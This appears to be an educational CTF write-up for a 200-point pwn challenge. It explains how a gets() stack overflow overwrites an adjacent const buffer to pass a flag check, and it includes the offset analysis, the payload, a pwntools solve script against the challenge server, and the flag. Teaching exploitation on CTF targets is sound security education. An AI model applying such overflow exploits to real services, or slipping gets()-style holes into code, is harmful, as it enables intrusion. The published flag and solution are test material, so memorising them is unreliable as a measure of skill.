# Two words, One problem · Pwn · 200 pts

> **Archive Writeup** — detailed/educational (Markdown only; no `.tex`/`.pdf`, ADR-0003).

**Flag:** `boroCTF{I_c@n_7ix_tH%s}`

## Challenge

> Hey, I made a typo and now have a string that I can't change. Can you fix it for me?

Remote: `nc 1xgu8bd1niap.boroctf.com 34069`

Handout: `chal.zip` containing the binary `chal` and source `two.c`.

## Recon

The source file `two.c` is provided, making this a white-box pwn. The program declares two stack-adjacent buffers of `BUFFSIZE = 37` bytes each:

```c
char non_constant[BUFFSIZE] = "I love";
const char constant[BUFFSIZE] = "barackCTF";
```

A menu loop offers two options:

- **Option 1 (check):** calls `check(non_constant, constant)` which runs `strcmp(c, "boroCTF")`. If the `const` buffer equals `"boroCTF"`, the flag is printed.
- **Option 2 (change):** calls `change(non_constant)` which does `gets(nc)` — an unbounded read into the `non_constant` buffer.

The flag-gate checks `constant` (declared `const char`), which can't be changed directly. The user-writable buffer is `non_constant`. The puzzle: how do you change something that's declared `const`?

## Vulnerability / key insight

The vulnerability is a classic **stack buffer overflow** via the deprecated `gets()` function.

`gets()` performs no bounds checking — it reads until a newline, regardless of how large the destination buffer is. The function signature is `void change(char *nc)` where `nc` points to `non_constant` on the stack.

The key architectural insight is **stack layout**: in the compiled binary, both `non_constant` and `constant` live on the same stack frame inside `main()`, and `constant` sits at a higher address (lower on the stack, since the stack grows downward — but allocated later, so at `rbp - 0x60` while `non_constant` is at `rbp - 0x90`). The gap between them is **48 bytes**.

Although the C source declares `constant` as `const`, at runtime this is a stack-allocated buffer (not in `.rodata`). The `const` keyword prevents accidental writes through the typed pointer in C, but there is no hardware enforcement on the stack — if you overflow past `non_constant`, you write directly into `constant`'s memory.

So the exploit is:
1. Select option 2 (change) to trigger `gets(non_constant)`.
2. Send a payload of 48 bytes of padding (to fill `non_constant` and bridge the gap), followed by `"boroCTF\x00"` — this overwrites the bytes of `constant` with the expected value.
3. Select option 1 (check): `strcmp(constant, "boroCTF")` now returns 0 → flag is printed.

**General lesson:** `const` on a local stack variable is a compile-time type annotation, not a memory protection guarantee. Any unchecked write (e.g., `gets`, `strcpy`) that reaches adjacent stack memory can silently overwrite it. The `gets()` function is categorically unsafe and has been removed from C11 — never use it.

## Exploitation

### Step 1 — Determine the offset

From disassembly (or source analysis with GDB/pwndbg), the two buffers sit on `main`'s stack frame:

- `non_constant` at `rbp - 0x90`
- `constant` at `rbp - 0x60`

Gap: `0x90 - 0x60 = 0x30 = 48` bytes.

### Step 2 — Build the payload

```
payload = b"A" * 48 + b"boroCTF\x00"
```

48 bytes of `A` fill `non_constant` (37 bytes) plus the slack between the two allocations (11 bytes). Then `"boroCTF\x00"` overwrites the start of `constant`.

### Step 3 — Interact with the service

1. Receive the menu prompt ending in `> `.
2. Send `"2"` to select "Write value" — triggers `gets(non_constant)`.
3. Receive the sub-prompt ending in `> `.
4. Send the payload.
5. Receive the menu prompt again.
6. Send `"1"` to select "Read values" / check — `strcmp(constant, "boroCTF")` passes, the flag is read from `flag.txt` and printed.

### Solve script

```python
#!/usr/bin/env python3
from pwn import *
import sys

context.binary = ELF("/work/handout/chal_extracted/chal", checksec=False)

if len(sys.argv) > 1 and sys.argv[1] == "remote":
    io = remote("1xgu8bd1niap.boroctf.com", 34069)
else:
    io = process("/work/handout/chal_extracted/chal")

# non_constant @ rbp-0x90, constant @ rbp-0x60 -> 48 bytes gap
payload = b"A" * 48 + b"boroCTF\x00"

io.recvuntil(b"> ")
io.sendline(b"2")              # change -> gets(non_constant)
io.recvuntil(b"> ")
io.sendline(payload)
io.recvuntil(b"> ")
io.sendline(b"1")              # check -> strcmp(constant,"boroCTF")==0 -> print flag

io.recvuntil(b"!\n")           # "nc constant!\n"
flag = io.recvline(timeout=5)
print(flag)
io.interactive()
```

Run against remote:

```
python3 solve.py remote
# -> boroCTF{I_c@n_7ix_tH%s}
```

## Flag & lesson

```
boroCTF{I_c@n_7ix_tH%s}
```

`const` on a stack variable is a C compiler constraint, not a runtime memory barrier. A single `gets()` call that overflows into an adjacent "immutable" buffer completely defeats the fiction of `const`-ness. The fix is trivial: replace `gets(nc)` with `fgets(nc, BUFFSIZE, stdin)` — the whole challenge collapses. Whenever you see `gets()` in a source handout, treat it as an immediate overflow primitive; the only question is what lies at the right offset on the stack.
